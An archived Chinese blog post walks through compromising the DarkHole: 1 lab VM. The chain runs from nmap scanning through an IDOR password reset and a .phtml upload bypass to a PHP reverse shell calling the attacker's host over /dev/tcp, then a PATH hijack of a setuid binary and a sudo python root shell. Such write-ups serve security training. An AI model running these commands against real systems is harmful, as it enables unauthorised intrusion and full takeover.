---
title: DarkHole 1
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/12/09/darkhole-1
published_at: '2026-12-09'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 'DarkHole: 1 信息收集 查看自己网络内存货主机： ip a sudo …'
license: 版权归原作者所有
content_hash: sha256:ccc4612e90c76269f7bcbf92e7d042dc9fb7bc78dd9faaedf312bb07fd27934a
---

> **原文标题**：DarkHole 1
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/12/09/darkhole-1>
> **发布日期**：2026-12-09 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年12月9日2026年12月9日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# DarkHole: 1

## 信息收集

查看自己网络内存货主机：

```bash
ip a
```

```bash
sudo nmap -sn 192.168.163.1/24
```

我自己得知192.168.163.130，进行端口扫描,大家在进行扫面的时候结果会和我在课上展示的不一样，但不过大家可以对每一个ip进行扫描也就是（sudo nmap –min-rate 10000 每一个ip）进行扫描。

注意：kali虚拟机网络模式必须是NAT,靶机的网络模式也必须是NAT，否则不在同一个网段，无法发现靶机。kali默认是桥接模式，需要大家自己手动修改为NAT模式。

下面是以最低10000的速率对192.168.163.130进行TCP协议扫描

```bash
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap --min-rate 10000 192.168.163.130
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-04 17:21 +0800
Nmap scan report for 192.168.163.130
Host is up (0.050s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 0.79 seconds
```

得到开放的TCP端口，我们解析来对这些开放的进行端口服务识别扫描，也可以叫做详细信息扫描：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap -sT -sV -sC -O  -p22,80,90 192.168.163.130
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-04 17:23 +0800
Nmap scan report for 192.168.163.130
Host is up (0.0020s latency).

PORT   STATE  SERVICE VERSION
22/tcp open   ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 e4:50:d9:50:5d:91:30:50:e9:b5:7d:ca:b0:51:db:74 (RSA)
|   256 73:0c:76:86:60:63:06:00:21:c2:36:20:3b:99:c1:f7 (ECDSA)
|_  256 54:53:4c:3f:4f:3a:26:f6:02:aa:9a:24:ea:1b:92:8c (ED25519)
80/tcp open   http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: DarkHole
|_http-server-header: Apache/2.4.41 (Ubuntu)
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
90/tcp closed dnsix
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.69 seconds
```

`-sT`以TCP协议扫描，`-sC`用默认的脚本进行扫描,`-sV`探测两个服务的版本，-O对具体的操作系统进行探测，-p22,80指定22和80端口进行扫描,可以增加一个关闭端口来增加nmap的系统识别效果，增加特征维度，建议增加！！！

得知是PHP，Ubutun,linux内核版本大致。

下面进行漏洞脚本扫描：

```bash
sudo namp --script=vuln -p22,80 192.168.163.130
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap --script=vuln -p22,80 192.168.163.130
[sudo] password for qingshu:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-04 17:39 +0800
Nmap scan report for 192.168.163.130
Host is up (0.0027s latency).

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
|_http-dombased-xss: Couldn't find any DOM based XSS.
|_http-vuln-cve2017-1001000: ERROR: Script execution failed (use -d to debug)
| http-cookie-flags:
|   /:
|     PHPSESSID:
|       httponly flag not set
|   /login.php:
|     PHPSESSID:
|_      httponly flag not set
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
| http-csrf:
| Spidering limited to: maxdepth=3; maxpagecount=20; withinhost=192.168.163.130
|   Found the following possible CSRF vulnerabilities:
|
|     Path: http://192.168.163.130:80/login.php
|     Form id: login__username
|     Form action: login.php
|
|     Path: http://192.168.163.130:80/register.php
|     Form id: login__username
|_    Form action:
| http-enum:
|   /login.php: Possible admin folder
|   /config/: Potentially interesting directory w/ listing on 'apache/2.4.41 (ubuntu)'
|   /css/: Potentially interesting directory w/ listing on 'apache/2.4.41 (ubuntu)'
|   /js/: Potentially interesting directory w/ listing on 'apache/2.4.41 (ubuntu)'
|_  /upload/: Potentially interesting directory w/ listing on 'apache/2.4.41 (ubuntu)'

Nmap done: 1 IP address (1 host up) scanned in 31.72 seconds
```

/login.php，/register.php，/config/，/upload/都是扫描出来的路径。

UDP扫描（此步骤可选，但不过这里不是我们的攻击面）：

```bash
sudo nmap -sU --top-ports 100 192.168.163.130
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap -sU --top-ports 100 192.168.163.130
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-04 17:33 +0800
Nmap scan report for 192.168.163.130
Host is up (0.0021s latency).
All 100 scanned ports on 192.168.163.130 are in ignored states.
Not shown: 60 closed udp ports (port-unreach), 40 open|filtered udp ports (no-response)

Nmap done: 1 IP address (1 host up) scanned in 57.79 seconds
```

UDP没有信息。

我们在浏览器（windows或则kali里面的浏览器皆可）打开http://192.168.163.130(此处需要填写你真实的靶机内网ip地址)

![image-20260804174319169](./images/02.webp)

![image-20260804174618060](./images/03.webp)

注册一首：

![image-20260804174636245](./images/04.webp)

## web渗透

随便填信息，然后登陆:

![image-20260804174745455](./images/05.webp)

详细信息和修改密码的功能，注意到url一栏出，?id=2，意味着刚才注册的用户被分配给id=2,有理由怀疑1是什么？

![image-20260804174927032](./images/06.webp)

不被允许，尝试抓包。

劫持修改密码功能：

此处用到的抓包软件是Yakit，大家上浏览器搜索下载就好了，选择面配置启动，打开内嵌浏览器即可。

![image-20260804175607867](./images/07.webp)

修改请求当中的id为1，返回成功修改密码：

![image-20260804175811524](./images/08.webp)

尝试登陆id为1的账户，由于不知道用户名，直接尝试用字典：

![image-20260804175926129](./images/09.webp)

admin似乎登录成功，与其它相应不一样：

![image-20260804180102217](./images/10.webp)

尝试登录：

![image-20260804180132281](./images/11.webp)

有上传文件功能，尝试上传webshell，前面已经知道是php架构。

我们准备一个反弹shell的php文件，这是反弹shell的php代码：

```php
<?php exec("/bin/bash -c 'bash -i > /dev/tcp/192.168.163.136/9001 0>&1'");?>
```

此处“/dev/tcp/192.168.163.136/9001”当中的9001是可以任意指定的，192.168.163.136是kali的ip地址（使用ip a命令查看）

修改一下ip和端口，然后监听：

```bash
nc -lvnp
```

去web上传反弹shell

![image-20260804194121627](./images/12.webp)

有白名单，尝试文件上传绕过，抓包：

![image-20260804194235642](./images/13.webp)

```bash
POST /dashboard.php?id=1 HTTP/1.1
Host: 192.168.163.130
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Safari/537.36
Origin: http://192.168.163.130
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Language: zh-CN,zh;q=0.9
Upgrade-Insecure-Requests: 1
Cache-Control: max-age=0
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryteASduBlnX3t20YW
Referer: http://192.168.163.130/dashboard.php?id=1
Accept-Encoding: gzip, deflate
Cookie: PHPSESSID=l33implh7h7t8b76g2734h5nvv
Content-Length: 6470

------WebKitFormBoundaryteASduBlnX3t20YW
Content-Disposition: form-data; name="fileToUpload"; filename="reshell.php"
Content-Type: application/octet-stream
```

尝试上传一个图片看看响应头：

```bash
POST /dashboard.php?id=1 HTTP/1.1
Host: 192.168.163.130
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Safari/537.36
Origin: http://192.168.163.130
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Cookie: PHPSESSID=l33implh7h7t8b76g2734h5nvv
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryWlGfTKv999vphfPw
Accept-Language: zh-CN,zh;q=0.9
Referer: http://192.168.163.130/dashboard.php?id=1
Accept-Encoding: gzip, deflate
Content-Length: 524136

------WebKitFormBoundaryWlGfTKv999vphfPw
Content-Disposition: form-data; name="fileToUpload"; filename="屏幕截图 2026-08-04 194233.png"
Content-Type: image/png
```

![image-20260804194414926](./images/14.webp)

先监听，后上传shell修改响应头：

![image-20260804194806898](./images/15.webp)

![image-20260804194817160](./images/16.webp)

失败，再次尝试得知，后端是对”filename字段进行校验”。从upload路径可知，只有白名单的文件才能上传成功：

![image-20260804195227678](./images/17.webp)

可以尝试怀疑，白名单是否真的是白名单，尝试其它拓展名：

![image-20260804195923602](./images/18.webp)

上传了一个txt，说明可能不是白名单，只是一个黑名单。

## 获得立足点

.phtml .phar都是可以作为php解析器解析的后缀拓展名。早期phptnml就是比较常用的，现在保留是为了兼容关系。在 PHP 中，**PHAR** (PHP Archive) 是一种**PHP 归档文件**格式，非常类似于 Java 中的 JAR 文件。它可以把整个 PHP 应用程序（包括多个 PHP 脚本、HTML、图片等）打包成一个单独的文件，非常方便分发和执行。

![image-20260804200420057](./images/19.webp)

成功反弹：

![image-20260804200515778](./images/20.webp)

shell缺少交互：

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

![image-20260804201230020](./images/21.webp)

```bash
www-data@darkhole:/home$ ls
ls
darkhole  john
www-data@darkhole:/home$ cd john
cd john
www-data@darkhole:/home/john$ ls
ls
file.py  password  toto  user.txt
www-data@darkhole:/home/john$ ls -la
ls -la
total 72
drwxrwxrwx 5 john john      4096 Jul 17  2021 .
drwxr-xr-x 4 root root      4096 Jul 16  2021 ..
-rw------- 1 john john      1722 Jul 17  2021 .bash_history
-rw-r--r-- 1 john john       220 Jul 16  2021 .bash_logout
-rw-r--r-- 1 john john      3771 Jul 16  2021 .bashrc
drwx------ 2 john john      4096 Jul 17  2021 .cache
drwxrwxr-x 3 john john      4096 Jul 17  2021 .local
-rw------- 1 john john        37 Jul 17  2021 .mysql_history
-rw-r--r-- 1 john john       807 Jul 16  2021 .profile
drwxrwx--- 2 john www-data  4096 Jul 17  2021 .ssh
-rwxrwx--- 1 john john         1 Jul 17  2021 file.py
-rwxrwx--- 1 john john         8 Jul 17  2021 password
-rwsr-xr-x 1 root root     16784 Jul 17  2021 toto
-rw-rw---- 1 john john        24 Jul 17  2021 user.txt
www-data@darkhole:/home/john$
```

从权限来看，对于toto文件有执行权：

```bash
file toto
toto: setuid ELF 64-bit LSB shared object, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=5f55e5cb083b2207ed23fc83f2dbf1cba931c868, for GNU/Linux 3.2.0, not stripped
www-data@darkhole:/home/john$
```

可执行文件。ELF

在www目录下发现darkhole.sql发现admin的密码：

![image-20260804203343643](./images/22.webp)

尝试ssh连接john无果，darkhole用户连接也失败，那说明这一条路行不通。

我们在john的家目录（/home/john）下发现属主是root的一个ELF可执行文件toto，通过ls -la我们得知www-data用户拥有可执行权限，意味着这很可能就是我们的攻击面。

关键在于，我们如何得知toto文件进行了什么操作，可以使用IDA进行ELF文件逆向分析

那么我们如何拿到toto文件，然后拿到windwos，也就是我们自己的物理机器分析呢？

可以使用python3 当中的web托管服务，这样我们能轻松地拿到toto文件，此处操作在windows的powershell也是可行的

我们在靶机当中开启托管服务，注意，此处开启托管服务的路径是/home/john。那么我们需要提前进入/home/john

```bash
cd /home/john
```

进入家目录，我们开启托管服务：

```bash
python3 -m http.server 9004
```

此处我把网页拖挂服务放在9004端口，对应的url就是http://靶机地址:9004/toto,那么我的靶机地址是192.168.163.130，对应的url也就是http://192.168.163.130:9004/toto

下载toto文件：

```bash
wget http://192.168.163.130:9004/toto
```

那么接下来使用IDA分析ELF文件，也就是刚才拿到toto文件

用户john 的id：

```bash
id john
uid=1001(john) gid=1001(john) groups=1001(john)
```

![image-20260804212108054](./images/23.webp)

在mian函数，0x3E9u转为10进制就是1001对应john。

toto执行是root身份，设置uid和gid为1001将用户转为john，之后执行id可执行文件。

去修改PATH里的id可执行文件。

程序的本意是：“以 john 的身份运行 `id` 命令”。 但因为命令名是相对路径，**可以伪造一个 `id` 放到 PATH 前面**，让 sh 执行你的假 `id`，而它以 **john 的权限**运行

下面是我们劫持PATH环境路径的操作：

![image-20260804220646011](./images/24.webp)

当我们创建好id文件，写入命令之后，记得文件“id”添加执行权限：

```bash
chmod +x id
```

然后再运行toto文件。

成功劫持id文件拿到john用户。

![image-20260804220759266](./images/25.webp)

得到john的passwrd，尝试拿这个去ssh连接：

```bash
sudo ssh [email protected]
```

![image-20260804220933830](./images/26.webp)

## 提权至Root

```bash
john@darkhole:~$ ls -la
total 72
drwxrwxrwx 5 john john      4096 Aug  4 14:04 .
drwxr-xr-x 4 root root      4096 Jul 16  2021 ..
-rw------- 1 john john      1722 Jul 17  2021 .bash_history
-rw-r--r-- 1 john john       220 Jul 16  2021 .bash_logout
-rw-r--r-- 1 john john      3771 Jul 16  2021 .bashrc
drwx------ 2 john john      4096 Jul 17  2021 .cache
-rwxrwx--- 1 john john         1 Jul 17  2021 file.py
drwxrwxr-x 3 john john      4096 Jul 17  2021 .local
-rw------- 1 john john        37 Jul 17  2021 .mysql_history
-rwxrwx--- 1 john john         8 Jul 17  2021 password
-rw-r--r-- 1 john john       807 Jul 16  2021 .profile
drwxrwx--- 2 john www-data  4096 Jul 17  2021 .ssh
-rwsr-xr-x 1 root root     16784 Jul 17  2021 toto
-rw-rw---- 1 john john        24 Jul 17  2021 user.txt
john@darkhole:~$ sudo -l
[sudo] password for john:
Matching Defaults entries for john on darkhole:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
User john may run the following commands on darkhole:
    (root) /usr/bin/python3 /home/john/file.py
```

我们ls -la 得知有一个文件叫做passwd:

```bash
john@darkhole:~$ ls -la
total 72
drwxrwxrwx 5 john john      4096 Aug  4 14:04 .
drwxr-xr-x 4 root root      4096 Jul 16  2021 ..
-rw------- 1 john john      1722 Jul 17  2021 .bash_history
-rw-r--r-- 1 john john       220 Jul 16  2021 .bash_logout
-rw-r--r-- 1 john john      3771 Jul 16  2021 .bashrc
drwx------ 2 john john      4096 Jul 17  2021 .cache
-rwxrwx--- 1 john john         1 Jul 17  2021 file.py
drwxrwxr-x 3 john john      4096 Jul 17  2021 .local
-rw------- 1 john john        37 Jul 17  2021 .mysql_history
-rwxrwx--- 1 john john         8 Jul 17  2021 password
-rw-r--r-- 1 john john       807 Jul 16  2021 .profile
drwxrwx--- 2 john www-data  4096 Jul 17  2021 .ssh
-rwsr-xr-x 1 root root     16784 Jul 17  2021 toto
-rw-rw---- 1 john john        24 Jul 17  2021 user.txt
```

使用cat 读取：

```bash
cat password
root123
```

我们大致可以确定是john的密码，

查看权限（sudo -l）：

```bash
sudo -l  # 回车之后提示输入密码，尝试root123,发现成功
john@darkhole:~$ sudo -l
[sudo] password for john:
Matching Defaults entries for john on darkhole:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
User john may run the following commands on darkhole:
    (root) /usr/bin/python3 /home/john/file.p
```

(root) /usr/bin/python3 /home/john/file.py提示我们，无需输入密码，就能以root身份执行file.py文件，而我们对于file.py文件有写入权限和执行权限。

file.py这个文件有root，而且也告知了python3。并且john可以读写。

当然此处也可以直接用nano 或者vim编辑器直接编辑，不一定非得用echo写入。

```bash
echo 'import os' > file.py
echo 'os.system("/bin/bash")' >> file.py
sudo /usr/bin/python3 /home/john/file.py
```

![image-20260804223353749](./images/27.webp)

必须加上sudo 才是以root身份执行file.py文件

成功拿到root；

![image-20260804223433542](./images/28.webp)

我们最后成功拿到root，代表我们拿到最高掌控权限。

## 总结

查考PATH劫持，Python获得bash。文件上传绕过，url参数可变漏洞，抓包操作。

[DarkHole 1](https://grrchmy.cn/2026/12/09/darkhole-1/)
<https://grrchmy.cn/2026/12/09/darkhole-1/>

作者
:   清屿

发布于
:   2026年12月9日

更新于
:   2026年12月9日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际
